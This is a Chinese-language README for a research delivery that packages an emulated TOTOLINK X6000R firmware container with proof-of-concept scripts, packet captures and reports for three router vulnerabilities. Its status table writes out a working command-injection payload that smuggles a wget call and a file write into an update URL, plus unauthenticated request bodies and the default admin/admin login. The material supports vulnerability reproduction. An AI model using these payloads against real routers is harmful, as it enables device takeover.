# TOTOLINK X6000R V9.4.0cu.1360_B20241207 —— 完整固件镜像 + CVE 复现交付

本目录是交付根目录。包含一个原厂 rootfs 的固件拟真镜像（`role=firmware`，rootfs-userspace / qemu-user）
和同一固件上 3 条 CVE 的复现三件套（PoC / PCAP / 报告）：

- CVE-2026-156603 —— `/usr/sbin/cloudupdate_check` 云端更新响应命令注入（system(wget …)）
- CVE-2026-156350 —— `/cgi-bin/cstecgi.cgi` `getCrpcConfig` 未认证状态变更（CRPC enable 0→1）
- CVE-2026-156604 —— `/usr/sbin/shttpd` `delVpnAccountCfg` 未认证栈缓冲区溢出（69 个 delRuleN → canary → SIGSEGV）

- 交付契约：`MANIFEST.json`（镜像 digest、固件溯源、checks/verification、tar_sha256/tar_bytes、CVE 条目）
- 固件镜像说明：`FIRMWARE.md`（来源、rootfs 改动集、仿真方式、已知偏差、凭据、验证方式）
- 漏洞报告：`REPORT-CVE-2026-156603.md`、`REPORT-CVE-2026-156350.md`、`REPORT-CVE-2026-156604.md`
- PoC：`poc/cve-2026-156603.py`、`poc/cve-2026-156350.py`、`poc/cve-2026-156604.py`
- 证据：`evidence/CVE-2026-156603.pcap`、`evidence/CVE-2026-156350.pcap`、`evidence/CVE-2026-156604.pcap`、
  `evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/`

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156603 | PASS | 50 | evidence/CVE-2026-156603.pcap | poc/cve-2026-156603.py | REPORT-CVE-2026-156603.md | cloudupdate_check system('wget -O /tmp/update.sh <url> -q') command injection: mock update response url 'http://172.17.0.1:18081/dummy; wget -q -O /dev/null http://172.17.0.1:18081/oob?n=RV-5db4a85ae73613c3edc93805; echo RV-5db4a85ae73613c3edc93805 > /tmp/injected_marker ;' executed in the container (GET /oob?n=RV-5db4a85ae73613c3edc93805 received by mock server; /tmp/injected_marker contains the nonce); benign control url only fetched /dummy with no /oob and no marker |
| CVE-2026-156350 | PASS | 24 | evidence/CVE-2026-156350.pcap | poc/cve-2026-156350.py | REPORT-CVE-2026-156350.md | unauthenticated POST /cgi-bin/cstecgi.cgi {"topicurl":"getCrpcConfig"} returns {"status":"1","url":"http://www.carystudio.com/router/wechatmanage/routerurl?url=","newPhoneUi":1} (no cookie/token) and persistently flips system.crpc.enable 0 -> 1 in /etc/config/system; same request to auth-flagged getWizardCfg returns {"errcode":-1,"errmsg":"token invalid"} and enable was 0 before the call |
| CVE-2026-156604 | PASS | 1642 | evidence/CVE-2026-156604.pcap | poc/cve-2026-156604.py | REPORT-CVE-2026-156604.md | unauthenticated /cgi-bin/cstecgi.cgi delVpnAccountCfg with 69 delRuleN fields (after 69 unauthenticated setVpnAccountCfg requests seeded 69 ppp_user login accounts) kills the forked request child with SIGSEGV (musl __stack_chk_fail NULL write after arr[68] overwrote the stack canary at sp+0x178; qemu -strace shows SIGSEGV si_addr=NULL and parent SIGCHLD si_status=11) and returns no HTTP response, while the 68-field control returns HTTP 200 {"success":true} and the listener keeps serving getSysStatusCfg HTTP 200 |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['images'][0];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i x6000r_full-940cu1360.tar
docker image inspect --format '{{.Id}}' x6000r_full:9.4.0cu.1360   # 应等于 MANIFEST 的 digest
```

## 启动与访问

```bash
docker run -dP --name x6000r-cve x6000r_full:9.4.0cu.1360
PORT=$(docker port x6000r-cve 80/tcp | head -1 | sed 's/.*://')
curl --noproxy '*' -sS -o /dev/null -w 'GET /index.html -> %{http_code}\n' "http://127.0.0.1:$PORT/index.html"
curl --noproxy '*' -sS -X POST "http://127.0.0.1:$PORT/cgi-bin/cstecgi.cgi" \
     -H 'Content-Type: application/json' --data '{"topicurl":"getSysStatusCfg"}'
```

启动后 `docker logs x6000r-cve` 应看到：

```
==== X6000R boot ... ====
session store before shttpd start:
-rw-r--r-- 1 root root 0 ... temp_status
starting: /usr/sbin/shttpd -root /web -ports 80
shttpd 1.42 started on port(s) 80, serving /web
```

CVE-2026-156603 的 PoC 另需宿主 mock 更新服务（PoC 自带，监听 0.0.0.0:<target 端口>），通过
`docker exec` 运行容器内 `/usr/sbin/cloudupdate_check`；步骤见 `REPORT-CVE-2026-156603.md` §4。

## 默认凭据

- Web 后台：`admin` / `admin`（固件 `etc/config/system` 的出厂默认值；仅限受控实验环境）。
- 无环境变量覆盖、无持久化卷：`docker restart`/`docker rm` 后状态回到出厂态（`/tmp` 被重建）。

## 已知现象

- 这是 **qemu-user 用户态仿真**（`fidelity=rootfs-userspace`，`emulation.mode=qemu-user`，arch aarch64），
  **不是整机/内核级仿真**：无 guest 内核、无设备树、无内核模块（MT7981 平台/switch/无线驱动）、无 MTD/闪存/
  factory 分区、无无线射频与硬件外设。逐条清单见 `FIRMWARE.md` 与 `MANIFEST.json` 的 `emulation.limitations`。
- 镜像内 `/bin/sh` 为 x86_64 busybox sh（`-> /emu/busybox`），`/emu/bin/{tcpcheck,uci}` 为 qemu shim；
  这是为了在未注册 binfmt 的 qemu-user 环境下让固件 `system()` 调用链可运行（详见 `FIRMWARE.md`）。
- 只启动了厂商 Web 服务 `/usr/sbin/shttpd`（`-root /web -ports 80`），没有跑 OpenWrt procd/rcS、
  `/usr/bin/cs_init`、`mngTimer` 以及 dropbear/dnsmasq/easymesh/wifi 等其它守护进程。
- 服务为 SHTTPD 1.42，默认 `HTTP/1.0` + `Connection: close`。
- `cloudupdate_check` 的联网自检需容器外网 TCP/53 可达（8.8.8.8 等 6 个硬编码 DNS IP）；离线环境不适用。
- 固件镜像未做任何瘦身/裁剪；厂商原始文件保留（除 `FIRMWARE.md` 列出的 `/bin/sh` 与 `/emu/*` 改动）。

## 安全声明

- 默认口令弱（`admin`/`admin`），且本镜像带有已知漏洞（CVE-2026-156603、CVE-2026-156350、CVE-2026-156604 等）。
- `docker run -P` 会把端口发布到宿主**所有接口**；**严禁**把该容器暴露到公网或不可信网络，
  仅在受控/隔离的实验环境（例如只绑定回环）中使用。
- 镜像内运行的是厂商固件二进制（不可信代码），但没有挂载宿主目录/凭据，也没有 docker.sock，
  不需要 `--privileged` / `--cap-add` / `--device` / `--network host`。
